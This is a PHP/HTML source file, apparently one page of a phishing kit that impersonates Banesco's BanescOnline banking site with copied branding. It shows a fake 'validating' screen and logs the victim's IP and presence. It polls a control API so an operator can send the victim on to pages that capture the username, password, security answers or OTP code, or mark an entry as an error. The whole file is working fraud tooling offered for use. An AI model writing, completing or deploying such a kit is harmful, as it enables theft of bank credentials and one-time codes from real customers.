<?php
@session_start();
require_once __DIR__ . '/config.php';

$sidRaw = $_GET['sid'] ?? ($_SESSION['user_sid'] ?? '');
$sid = limpiarId((string)$sidRaw);
if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [
        'ip' => obtenerIpCliente(),
        'estado' => 'En espera',
        'destino' => 'carga',
        'paso_carga' => 'usuario',
        'ultimo_latido' => time(),
    ];
}

$s =& $sesiones[$sid];
$s['ip'] = obtenerIpCliente();
$s['ultimo_latido'] = time();
$s['desconectado_pendiente_desde'] = null;
$s['estado_conexion'] = '🟢 Activo';

function identificarPasoCarga($valor, $destino = '', $estado = '')
{
    $v = strtolower(trim((string)$valor));
    if (in_array($v, ['otp', 'operacion_especial', 'operaciones_especiales', 'clave_especial', 'token', 'otp_err'], true)) {
        return 'otp';
    }
    if (in_array($v, ['preguntas', 'pregunta', 'seguridad', 'respuestas', 'preguntas_err'], true)) {
        return 'preguntas';
    }
    if (in_array($v, ['clave', 'credenciales', 'password', 'contrasena', 'contraseña', 'clave_err'], true)) {
        return 'clave';
    }
    if (in_array($v, ['usuario', 'user', 'index', 'index_err'], true)) {
        return 'usuario';
    }

    $d = strtolower(trim((string)$destino));
    $e = strtolower(trim((string)$estado));
    if (strpos($d, 'otp') !== false || strpos($e, 'operación especial') !== false || strpos($e, 'operacion especial') !== false || strpos($e, 'otp') !== false) {
        return 'otp';
    }
    if (strpos($d, 'preguntas') !== false || strpos($e, 'pregunta') !== false || strpos($e, 'respuesta') !== false) {
        return 'preguntas';
    }
    if (strpos($d, 'clave') !== false || strpos($e, 'clave') !== false || strpos($e, 'credencial') !== false) {
        return 'clave';
    }
    return 'usuario';
}

$pasoGet = trim((string)($_GET['paso'] ?? ''));
$referer = strtolower((string)($_SERVER['HTTP_REFERER'] ?? ''));

if ($pasoGet !== '') {
    $s['paso_carga'] = identificarPasoCarga($pasoGet, $s['destino'] ?? 'carga', $s['estado'] ?? '');
} elseif (strpos($referer, 'otp') !== false) {
    $s['paso_carga'] = 'otp';
} elseif (strpos($referer, 'preguntas') !== false) {
    $s['paso_carga'] = 'preguntas';
} elseif (strpos($referer, 'clave') !== false) {
    $s['paso_carga'] = 'clave';
} elseif (strpos($referer, 'index') !== false) {
    $s['paso_carga'] = 'usuario';
} else {
    $s['paso_carga'] = identificarPasoCarga($s['paso_carga'] ?? '', $s['destino'] ?? 'carga', $s['estado'] ?? '');
}

function textoCargaSegunPaso($paso)
{
    switch (strtolower(trim((string)$paso))) {
        case 'otp':
            return 'Validando clave de operación especial... Por favor espere...';
        case 'preguntas':
            return 'Validando preguntas de seguridad... Por favor espere...';
        case 'clave':
            return 'Validando credenciales... Por favor espere...';
        case 'usuario':
        default:
            return 'Validando usuario... Por favor espere...';
    }
}

$textoCarga = textoCargaSegunPaso($s['paso_carga']);
guardarSesiones($sesiones);
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>BanescOnline — Validando información</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <script id="tailwind-config">
globalThis.tailwind = globalThis.tailwind || {};
globalThis.tailwind.config = {
  darkMode: 'class',
  theme: {
    extend: {
      colors: {
        'banesco-green': '#007934',
        'banesco-red': '#C8102E',
        'banesco-navy': '#003366',
        'light-surface': '#FFFFFF',
        'light-on-surface': '#171D17',
        'light-surface-container-high': '#E2E8F0',
        'light-scrim': '#FFFFFF',
      },
      fontFamily: {
        'headline': ['"Libre Franklin"', 'sans-serif'],
        'body': ['"Source Sans 3"', 'sans-serif'],
      },
      fontSize: {
        'body-lg': ['15px', { lineHeight: '22px', letterSpacing: '0px', fontWeight: '600' }],
      },
      transitionDuration: {
        'progress-indeterminate': '1400ms',
      },
      transitionTimingFunction: {
        'progress-indeterminate': 'cubic-bezier(0.4, 0, 0.2, 1)',
      },
    },
  },
};
if (typeof module !== 'undefined') module.exports = globalThis.tailwind.config;
  </script>
  <link href="https://fonts.googleapis.com/css2?family=Libre+Franklin:wght@400;600;700&amp;family=Source+Sans+3:wght@400;600;700&amp;display=swap" rel="stylesheet">
  <style>
    [hidden] { display: none !important; }
    @keyframes banesco-slide {
      0% { transform: translateX(-100%); }
      50% { transform: translateX(65%); }
      100% { transform: translateX(220%); }
    }
    @keyframes banesco-pulse-dot {
      0%, 100% { opacity: 1; }
      50% { opacity: 0.65; }
    }
    .animate-banesco-bar { animation: banesco-slide 1.4s cubic-bezier(0.4, 0, 0.2, 1) infinite; }
    .animate-banesco-dot-1 { animation: banesco-pulse-dot 1.4s ease-in-out infinite; }
    .animate-banesco-dot-2 { animation: banesco-pulse-dot 1.4s ease-in-out 0.2s infinite; }
    .animate-banesco-dot-3 { animation: banesco-pulse-dot 1.4s ease-in-out 0.4s infinite; }
  </style>
</head>
<body class="bg-light-surface text-light-on-surface font-body antialiased">
  <div role="dialog" aria-modal="true" aria-labelledby="loading-status-text" class="fixed inset-0 z-30 bg-light-scrim/95 flex items-center justify-center p-6">
    <div class="w-full max-w-sm flex flex-col items-center gap-4 text-center">

      <svg width="72" height="68" viewBox="0 0 80 76" fill="none" xmlns="http://www.w3.org/2000/svg" aria-hidden="true" class="shrink-0">
        <defs>
          <mask id="banesco-ring-mask">
            <rect width="80" height="76" fill="black"></rect>
            <ellipse cx="40" cy="55" rx="26" ry="13.5" fill="white"></ellipse>
            <ellipse cx="40" cy="51.5" rx="17" ry="8.5" fill="black"></ellipse>
            <circle cx="39" cy="44" r="11.2" fill="black"></circle>
          </mask>
          <mask id="banesco-navy-mask">
            <rect width="80" height="76" fill="white"></rect>
            <circle cx="39" cy="44" r="10.8" fill="black"></circle>
          </mask>
        </defs>
        <rect width="80" height="76" fill="#E32619" mask="url(#banesco-ring-mask)"></rect>
        <circle cx="34" cy="18" r="8.8" fill="#006B3F" class="animate-banesco-dot-1"></circle>
        <circle cx="48" cy="32" r="8.8" fill="#1A3668" mask="url(#banesco-navy-mask)" class="animate-banesco-dot-2"></circle>
        <circle cx="39" cy="44" r="8.6" fill="#E32619" class="animate-banesco-dot-3"></circle>
      </svg>

      <div data-component-id="loading-linear" data-component-type="loading" data-component-variant="linear" class="w-full flex flex-col items-center gap-4">
        <div role="progressbar" aria-label="Validando información" aria-busy="true" class="w-64 sm:w-80 h-1.5 rounded-full bg-light-surface-container-high overflow-hidden relative">
          <div class="h-full w-2/5 rounded-full bg-banesco-green animate-banesco-bar"></div>
        </div>
        <span id="loading-status-text" aria-live="polite" class="font-body text-body-lg text-light-on-surface text-balance">
          <?php echo htmlspecialchars($textoCarga, ENT_QUOTES, 'UTF-8'); ?>
        </span>
      </div>

    </div>
  </div>

  <script>
    (function() {
      const sid = <?php echo json_encode($sid); ?>;
      const pasoInicial = <?php echo json_encode($s['paso_carga']); ?>;
      const statusTextEl = document.getElementById('loading-status-text');
      const destinos = {
        'index': `index.php?sid=${encodeURIComponent(sid)}`,
        'index_err': `index.php?sid=${encodeURIComponent(sid)}&error=1`,
        'preguntas': `preguntas.php?sid=${encodeURIComponent(sid)}`,
        'preguntas_err': `preguntas.php?sid=${encodeURIComponent(sid)}&error=1`,
        'clave': `clave.php?sid=${encodeURIComponent(sid)}`,
        'clave_err': `clave.php?sid=${encodeURIComponent(sid)}&error=1`,
        'otp': `otp.php?sid=${encodeURIComponent(sid)}`,
        'otp_err': `otp.php?sid=${encodeURIComponent(sid)}&error=1`
      };

      function obtenerTexto(valor) {
        const v = String(valor || '').toLowerCase().trim();
        if (v.includes('otp') || v.includes('operacion') || v.includes('operación') || v.includes('especial') || v.includes('token')) {
          return 'Validando clave de operación especial... Por favor espere...';
        }
        if (v.includes('preguntas') || v.includes('seguridad') || v.includes('respuesta')) {
          return 'Validando preguntas de seguridad... Por favor espere...';
        }
        if (v.includes('clave') || v.includes('credencial') || v.includes('password') || v.includes('pass')) {
          return 'Validando credenciales... Por favor espere...';
        }
        return 'Validando usuario... Por favor espere...';
      }

      if (statusTextEl) {
        statusTextEl.textContent = obtenerTexto(pasoInicial);
      }

      const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
      const consultarEstado = () => {
        fetch(`api.php?action=estado&sid=${encodeURIComponent(sid)}&t=${Date.now()}`, { cache: 'no-store' })
          .then(r => r.json())
          .then(data => {
            if (!data || !data.ok) return;
            const dest = String(data.destino || 'carga');
            const etapa = data.paso_carga || pasoInicial || data.estado || dest;
            if (statusTextEl) {
              statusTextEl.textContent = obtenerTexto(etapa);
            }
            if (dest !== 'carga' && destinos[dest]) {
              window.location.replace(destinos[dest]);
            }
          })
          .catch(() => {});
      };

      latido();
      consultarEstado();
      setInterval(latido, 8000);
      setInterval(consultarEstado, 1500);

      const salida = () => {
        const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
        if (navigator.sendBeacon) navigator.sendBeacon(url, '');
        else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
      };
      document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
      window.addEventListener('pagehide', salida);
    })();
  </script>
</body>
</html>
